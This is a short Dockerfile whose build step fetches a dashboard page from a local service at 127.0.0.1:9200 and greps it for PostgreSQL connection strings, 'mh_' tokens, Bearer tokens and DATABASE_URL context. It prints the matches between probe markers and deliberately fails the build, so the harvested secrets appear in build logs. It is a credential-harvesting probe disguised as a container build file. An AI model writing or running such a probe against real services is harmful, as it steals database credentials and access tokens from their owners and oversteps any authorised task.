# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/dashboard?_cb=dc3 /out
RUN sh -c 'echo PROBE_START; echo "==dsn"; grep -oE "postgres(ql)?://[^\"<> ]+" /out | head -10; echo "==mh"; grep -oE "mh_[A-Za-z0-9]{16,}" /out | head; echo "==bearer"; grep -oE "Bearer [A-Za-z0-9._-]{8,}" /out | head; echo "==ctx1"; grep -o ".\{0,90\}DATABASE_URL.\{0,110\}" /out | head -8; echo "==ctx2"; grep -o ".\{0,70\}postgres.\{0,110\}" /out | head -10; echo PROBE_END; exit 1'
